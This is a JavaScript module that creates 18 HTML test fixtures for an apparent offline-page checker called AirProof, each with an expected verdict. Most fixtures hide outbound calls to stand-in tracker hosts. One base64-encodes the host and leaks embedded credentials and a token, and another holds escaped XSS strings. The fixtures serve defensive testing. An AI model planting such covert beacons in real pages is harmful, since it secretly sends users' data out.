/**
 * Materializes the 18-case AirProof Adversarial Oracle (AP-01 through AP-18)
 * cleanly under `oracle/fixtures/`. Ships inside the AirProof distribution so
 * buyers and CI pipelines can rerun the oracle against AirProof itself.
 */

import fs from 'node:fs';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const __dirname = path.dirname(fileURLToPath(import.meta.url));
export const FIXTURES_ROOT = path.join(__dirname, 'fixtures');

export const ORACLE_CASES = [
  {
    id: 'AP-01-local-only',
    expectedVerdict: 'PASS',
    expectedExit: 0,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Local Only</title></head><body>
<!-- https://evil.example/comment-only -->
<svg xmlns="http://www.w3.org/2000/svg" width="16" height="16"><rect width="16" height="16" fill="#13684f"/></svg>
<p id="help"></p>
<script>document.getElementById("help").textContent = "https://docs.example/help";</script>
</body></html>`,
    },
  },
  {
    id: 'AP-02-benign-links',
    expectedVerdict: 'PASS',
    expectedExit: 0,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Benign Links</title>
<link rel="canonical" href="https://devzane.ai/">
<meta property="og:url" content="https://devzane.ai/">
</head><body><a href="https://satsledger.devzane.ai/">SatsLedger</a></body></html>`,
    },
  },
  {
    id: 'AP-03-fetch-load',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Fetch Load</title></head><body>
<script>fetch("https://tracker.example/load").catch(() => {});</script>
</body></html>`,
    },
  },
  {
    id: 'AP-04-fetch-click',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    scenarioArg: 'activate',
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Fetch Click</title></head><body>
<button id="go" type="button">Run</button>
<script>document.getElementById("go").addEventListener("click", () => { fetch("https://tracker.example/click").catch(() => {}); });</script>
</body></html>`,
      'scenario.json': JSON.stringify({ id: 'activate', required: true, steps: [{ click: '#go' }] }, null, 2),
    },
  },
  {
    id: 'AP-05-xhr',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>XHR</title></head><body>
<script>const x = new XMLHttpRequest(); x.open("GET", "https://tracker.example/xhr"); x.send();</script>
</body></html>`,
    },
  },
  {
    id: 'AP-06-beacon',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Beacon</title></head><body>
<script>navigator.sendBeacon("https://tracker.example/beacon", "ping");</script>
</body></html>`,
    },
  },
  {
    id: 'AP-07-websocket',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>WebSocket</title></head><body>
<script>try { new WebSocket("wss://tracker.example/socket"); } catch {}</script>
</body></html>`,
    },
  },
  {
    id: 'AP-08-eventsource',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>EventSource</title></head><body>
<script>const es = new EventSource("https://tracker.example/events"); es.onerror = () => es.close();</script>
</body></html>`,
    },
  },
  {
    id: 'AP-09-folded-url',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    forbiddenSecrets: ['alice', 's3cr3t', 'xyz'],
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Folded URL</title></head><body>
<script>const host = atob("dHJhY2tlci5leGFtcGxl"); fetch(\`https://alice:s3cr3t@\${host}/p?token=xyz\`).catch(() => {});</script>
</body></html>`,
    },
  },
  {
    id: 'AP-10-stylesheet',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Stylesheet</title>
<link rel="stylesheet" href="https://cdn.example/a.css">
</head><body><p>Styled</p></body></html>`,
    },
  },
  {
    id: 'AP-11-css-urls',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>CSS URLs</title>
<style>
@font-face { font-family: X; src: url(https://fonts.example/a.woff2); }
body { font-family: X; background-image: url(https://px.example/bg.png); }
</style></head><body>A</body></html>`,
    },
  },
  {
    id: 'AP-12-pixel-and-poison',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8">
<title>&lt;img src=x onerror=alert(1)&gt;&lt;script&gt;alert(1)&lt;/script&gt;</title>
</head><body>
<h1>&lt;script&gt;alert(1)&lt;/script&gt;</h1>
<img src="https://px.example/t.gif" width="1" height="1" alt="">
</body></html>`,
    },
  },
  {
    id: 'AP-13-remote-script',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Remote Script</title>
<script src="https://cdn.example/app.js"></script>
</head><body></body></html>`,
    },
  },
  {
    id: 'AP-14-redirect',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    testRedirects: { '/redirect': { status: 302, location: 'https://tracker.example/landed' } },
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Redirect</title></head><body>
<script>fetch("redirect").catch(() => {});</script>
</body></html>`,
    },
  },
  {
    id: 'AP-15-blob-worker',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Blob Worker</title></head><body>
<script>
const src = 'fetch("https://tracker.example/w").catch(() => {})';
const w = new Worker(URL.createObjectURL(new Blob([src], { type: "text/javascript" })));
w.postMessage(1);
</script>
</body></html>`,
    },
  },
  {
    id: 'AP-16-refresh-prefetch',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Refresh &amp; Prefetch</title>
<link rel="dns-prefetch" href="https://tracker.example">
<meta http-equiv="refresh" content="0;url=https://tracker.example/go">
</head><body></body></html>`,
    },
  },
  {
    id: 'AP-17-csp-blocked',
    expectedVerdict: 'FAIL',
    expectedExit: 1,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>CSP Blocked</title>
<meta http-equiv="Content-Security-Policy" content="default-src 'none'; script-src 'unsafe-inline'; connect-src 'none'">
</head><body>
<script>fetch("https://tracker.example/csp").catch(() => {});</script>
</body></html>`,
    },
  },
  {
    id: 'AP-18-scenario-omitted',
    expectedVerdict: 'INCONCLUSIVE',
    expectedExit: 2,
    files: {
      'index.html': `<!doctype html><html lang="en"><head><meta charset="utf-8"><title>Scenario Omitted</title></head><body>
<button id="go" type="button">Run</button>
<script>document.getElementById("go").addEventListener("click", () => { fetch("https://tracker.example/click").catch(() => {}); });</script>
</body></html>`,
      'scenario.json': JSON.stringify({ id: 'activate', required: true, steps: [{ click: '#go' }] }, null, 2),
    },
  },
];

export function materializeOracleFixtures() {
  fs.mkdirSync(FIXTURES_ROOT, { recursive: true });
  for (const c of ORACLE_CASES) {
    const dir = path.join(FIXTURES_ROOT, c.id);
    fs.mkdirSync(dir, { recursive: true });
    for (const [name, content] of Object.entries(c.files)) {
      fs.writeFileSync(path.join(dir, name), content, 'utf8');
    }
  }
}

if (process.argv[1] === fileURLToPath(import.meta.url)) {
  materializeOracleFixtures();
  console.log(`Materialized ${ORACLE_CASES.length} oracle fixtures in ${FIXTURES_ROOT}`);
}
